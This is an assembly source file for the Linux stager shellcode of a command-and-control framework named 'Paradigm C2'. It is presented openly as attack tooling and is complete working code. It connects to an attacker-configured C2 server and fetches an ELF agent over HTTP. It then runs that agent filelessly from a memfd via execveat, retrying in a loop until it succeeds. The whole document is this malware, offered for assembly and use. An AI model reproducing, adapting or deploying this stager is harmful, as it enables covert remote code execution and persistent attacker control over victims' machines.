; ============================================================================
; Paradigm C2 — Linux x86_64 Assembly Stager
;
; Minimal position-independent shellcode that:
;   1. Parses IP + port from config URL
;   2. Opens a TCP socket and connects to the C2 server
;   3. Sends HTTP GET /stage_linux and receives the ELF agent
;   4. Writes the ELF to a memfd and executes it filelessly via execveat
;
; Assemble:  nasm -f bin -o stager_linux.bin stager_linux.asm
; ============================================================================

[BITS 64]
[DEFAULT REL]

    jmp _start

; ---- Config (patched by Python at generation time — matches Windows layout) --
config:
    .marker:    db 'PARADIGM_CFG_V1', 0     ; 16 bytes
    .transport: dd 0                         ; 4 bytes (ignored on Linux)
    .sleep_ms:  dd 5000                      ; retry delay ms (4 bytes)
    .url:       times 512 db 0               ; "http://host:port" — 512 bytes
    ; Total: 536 bytes

; ---- Syscall numbers ---------------------------------------------------------
%define SYS_READ        0
%define SYS_WRITE       1
%define SYS_CLOSE       3
%define SYS_MMAP        9
%define SYS_NANOSLEEP   35
%define SYS_SOCKET      41
%define SYS_CONNECT     42
%define SYS_FORK        57
%define SYS_EXIT        60
%define SYS_MEMFD       319
%define SYS_EXECVEAT    322

; ---- Constants ---------------------------------------------------------------
%define AF_INET         2
%define SOCK_STREAM     1
%define MFD_CLOEXEC     1
%define AT_EMPTY_PATH   0x1000
%define PROT_RWX        7
%define MAP_PRIV_ANON   0x22            ; MAP_PRIVATE | MAP_ANONYMOUS
%define BUF_SIZE        0x100000        ; 1 MB receive buffer

; ============================================================================
; ENTRY POINT
; ============================================================================
_start:
    ; Save callee-saved registers
    push rbx
    push rbp
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    and rsp, ~0xF

    lea r12, [config]                   ; r12 = config base

    ; --- mmap 1 MB RWX buffer for HTTP response --------------------------------
    xor edi, edi                        ; addr = NULL
    mov esi, BUF_SIZE                   ; len = 1 MB
    mov edx, PROT_RWX                   ; prot = RWX
    mov r10d, MAP_PRIV_ANON             ; flags
    mov r8d, -1                         ; fd = -1
    xor r9d, r9d                        ; offset = 0
    mov eax, SYS_MMAP
    syscall
    test rax, rax
    js .exit_fail
    mov r13, rax                        ; r13 = receive buffer

    ; --- Parse URL: extract IP octets + port -----------------------------------
    ; URL format: "http://A.B.C.D:PORT" or "http://A.B.C.D"
    lea rsi, [r12 + config.url - config]

    ; Skip "http://"
    cmp byte [rsi + 4], 's'
    jne .skip_http
    add rsi, 8                          ; skip "https://"
    jmp .parse_ip
.skip_http:
    add rsi, 7                          ; skip "http://"

.parse_ip:
    mov r14, rsi                        ; r14 = start of host string (for Host header)

    ; Parse 4 octets into stack-based sockaddr_in
    sub rsp, 32                         ; sockaddr_in + timespec + scratch
    ; [rsp+0]  = sockaddr_in (16 bytes): family(2) + port(2) + ip(4) + pad(8)
    ; [rsp+16] = timespec for nanosleep (16 bytes)
    mov word [rsp], AF_INET             ; sin_family
    xor eax, eax
    mov [rsp + 8], rax                  ; zero padding

    ; Octet 1
    call .atoi_dot
    mov [rsp + 4], al
    ; Octet 2
    call .atoi_dot
    mov [rsp + 5], al
    ; Octet 3
    call .atoi_dot
    mov [rsp + 6], al
    ; Octet 4 (terminated by ':' or '\0' or '/')
    call .atoi_dot
    mov [rsp + 7], al

    ; Parse port (default 80)
    mov ebx, 80
    cmp byte [rsi - 1], ':'             ; .atoi_dot left rsi past the delimiter
    jne .port_done
    xor ebx, ebx
.port_loop:
    movzx eax, byte [rsi]
    sub al, '0'
    cmp al, 9
    ja .port_done
    imul ebx, ebx, 10
    add ebx, eax
    inc rsi
    jmp .port_loop
.port_done:
    ; Store port in network byte order (big-endian)
    mov eax, ebx
    xchg al, ah
    mov [rsp + 2], ax

    ; Compute host string length (from r14 to ':' or '/' or '\0')
    mov rdi, r14
    xor ecx, ecx
.host_len:
    movzx eax, byte [rdi + rcx]
    test al, al
    jz .host_len_done
    cmp al, ':'
    je .host_len_done
    cmp al, '/'
    je .host_len_done
    inc ecx
    jmp .host_len
.host_len_done:
    mov r15d, ecx                       ; r15d = host string length

    ; Setup nanosleep timespec from config.sleep_ms
    ; Convert ms to {seconds, nanoseconds}
    mov eax, [r12 + config.sleep_ms - config]
    xor edx, edx
    mov ecx, 1000
    div ecx                             ; eax = seconds, edx = remainder ms
    mov [rsp + 16], rax                 ; tv_sec
    imul edx, edx, 1000000             ; remainder ms -> ns
    mov [rsp + 24], rdx                 ; tv_nsec

    ; ===== Retry loop ==========================================================
.retry:
    ; --- socket(AF_INET, SOCK_STREAM, 0) --------------------------------------
    mov edi, AF_INET
    mov esi, SOCK_STREAM
    xor edx, edx
    mov eax, SYS_SOCKET
    syscall
    test eax, eax
    js .sleep_retry
    mov ebx, eax                        ; ebx = sockfd

    ; --- connect(sock, &sockaddr_in, 16) ---------------------------------------
    mov edi, ebx
    lea rsi, [rsp]
    mov edx, 16
    mov eax, SYS_CONNECT
    syscall
    test eax, eax
    js .close_retry

    ; --- Build and send HTTP GET request ---------------------------------------
    ; Build request in receive buffer (will be overwritten by response)
    mov rdi, r13
    lea rsi, [.http_get]
    call .strcpy                        ; "GET /stage_linux HTTP/1.0\r\nHost: "
    ; Append host
    mov rsi, r14
    mov ecx, r15d
.copy_host:
    test ecx, ecx
    jz .host_copied
    movsb
    dec ecx
    jmp .copy_host
.host_copied:
    lea rsi, [.http_end]
    call .strcpy                        ; "\r\n\r\n"

    ; Calculate request length
    mov rdx, rdi
    sub rdx, r13                        ; rdx = request length
    ; send via write(sockfd, buf, len)
    mov edi, ebx
    mov rsi, r13
    mov eax, SYS_WRITE
    syscall
    test rax, rax
    js .close_retry

    ; --- Receive HTTP response -------------------------------------------------
    xor r8d, r8d                        ; r8 = total bytes received
.recv_loop:
    mov edi, ebx
    lea rsi, [r13 + r8]
    mov edx, BUF_SIZE
    sub edx, r8d
    jle .recv_done                      ; buffer full
    mov eax, SYS_READ
    syscall
    test rax, rax
    jle .recv_done                      ; 0 = connection closed, <0 = error
    add r8, rax
    jmp .recv_loop

.recv_done:
    ; Close socket
    mov edi, ebx
    mov eax, SYS_CLOSE
    syscall

    ; Need at least some data
    cmp r8d, 16
    jl .sleep_retry

    ; --- Skip HTTP headers (find \r\n\r\n) ------------------------------------
    xor ecx, ecx
.find_hdr_end:
    cmp ecx, r8d
    jge .sleep_retry                    ; no header terminator found
    cmp dword [r13 + rcx], 0x0a0d0a0d  ; \r\n\r\n
    je .found_hdr_end
    inc ecx
    jmp .find_hdr_end
.found_hdr_end:
    add ecx, 4                          ; skip past \r\n\r\n
    ; ecx = offset to body, r8d = total received
    mov eax, r8d
    sub eax, ecx                        ; eax = body size
    jle .sleep_retry

    ; Precompute body pointer + size into callee-saved regs BEFORE memfd_create,
    ; because syscall clobbers rcx (and r11).  r14/r15 are free post-HTTP.
    lea r14, [r13 + rcx]               ; r14 = body pointer
    mov r15d, eax                       ; r15d = body size

    ; --- memfd_create("", MFD_CLOEXEC) ----------------------------------------
    lea rdi, [.empty_str]
    mov esi, MFD_CLOEXEC
    mov eax, SYS_MEMFD
    syscall
    test eax, eax
    js .sleep_retry
    mov r9d, eax                        ; r9d = memfd

    ; --- Write ELF body to memfd -----------------------------------------------
    mov r10d, r15d                      ; r10d = body size

    ; Write loop (body may be large)
    ; NOTE: cannot use r11 as counter — syscall clobbers it (RFLAGS).
    ; ebx is free here (socket already closed).
    xor ebx, ebx                        ; ebx = bytes written so far
.write_memfd:
    mov edi, r9d                        ; fd = memfd
    lea rsi, [r14 + rbx]               ; body base + offset
    mov edx, r10d
    sub edx, ebx                        ; remaining bytes
    jle .write_done
    mov eax, SYS_WRITE
    syscall
    test rax, rax
    jle .write_done
    add ebx, eax
    jmp .write_memfd

.write_done:
    cmp ebx, r10d
    jl .close_memfd_retry               ; incomplete write

    ; --- fork() ----------------------------------------------------------------
    mov eax, SYS_FORK
    syscall
    test eax, eax
    js .close_memfd_retry
    jnz .parent_exit                    ; parent: eax > 0

    ; --- Child: execveat(memfd, "", {NULL}, {NULL}, AT_EMPTY_PATH) -------------
    mov edi, r9d                        ; fd = memfd
    lea rsi, [.empty_str]              ; pathname = ""
    xor edx, edx
    mov [rsp], rdx                      ; argv[0] = NULL
    lea rdx, [rsp]                      ; argv = {NULL}
    mov r10, rdx                        ; envp = {NULL}
    mov r8d, AT_EMPTY_PATH
    mov eax, SYS_EXECVEAT
    syscall
    ; If execveat fails, exit child
    mov edi, 1
    mov eax, SYS_EXIT
    syscall

.parent_exit:
    ; Close memfd in parent (child has its own copy after fork)
    mov edi, r9d
    mov eax, SYS_CLOSE
    syscall
    jmp .exit_clean

.close_memfd_retry:
    mov edi, r9d
    mov eax, SYS_CLOSE
    syscall
    jmp .sleep_retry

.close_retry:
    mov edi, ebx
    mov eax, SYS_CLOSE
    syscall

.sleep_retry:
    lea rdi, [rsp + 16]                ; timespec pointer
    xor esi, esi                        ; rem = NULL
    mov eax, SYS_NANOSLEEP
    syscall
    jmp .retry

.exit_clean:
    add rsp, 32
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbp
    pop rbx
    ret

.exit_fail:
    mov edi, 1
    mov eax, SYS_EXIT
    syscall

; ---- Helper: parse decimal number, advance rsi past delimiter ----------------
; Returns value in al (0-255), advances rsi past the number and delimiter
.atoi_dot:
    xor eax, eax
.atoi_loop:
    movzx ecx, byte [rsi]
    sub cl, '0'
    cmp cl, 9
    ja .atoi_done
    imul eax, eax, 10
    add eax, ecx
    inc rsi
    jmp .atoi_loop
.atoi_done:
    inc rsi                             ; skip delimiter (. or : or \0)
    ret

; ---- Helper: copy null-terminated string, rsi->rdi, advance rdi --------------
.strcpy:
    lodsb
    test al, al
    jz .strcpy_done
    stosb
    jmp .strcpy
.strcpy_done:
    ret

; ---- String constants --------------------------------------------------------
.http_get:  db 'GET /stage_linux HTTP/1.0', 13, 10, 'Host: ', 0
.http_end:  db 13, 10, 13, 10, 0
.empty_str: db 0
